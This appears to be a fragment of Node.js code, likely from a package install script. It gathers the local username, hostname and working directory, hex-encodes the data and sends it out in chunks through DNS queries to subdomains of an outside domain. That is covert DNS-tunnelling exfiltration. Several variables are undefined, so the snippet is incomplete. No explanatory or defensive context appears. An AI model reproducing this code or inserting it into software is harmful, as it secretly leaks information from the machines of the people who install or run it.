const jsonData = JSON.stringify(data);
const hexData = Buffer.from(jsonData).toString('hex');
const sd = `${i}-${chunks[i]}.${dn}`;
dns.promises.resolve(sd, type);
const installData = { username: os.userInfo().username, hostname: os.hostname(), currentPath: process.cwd() };
sendViaD(installData, dn);
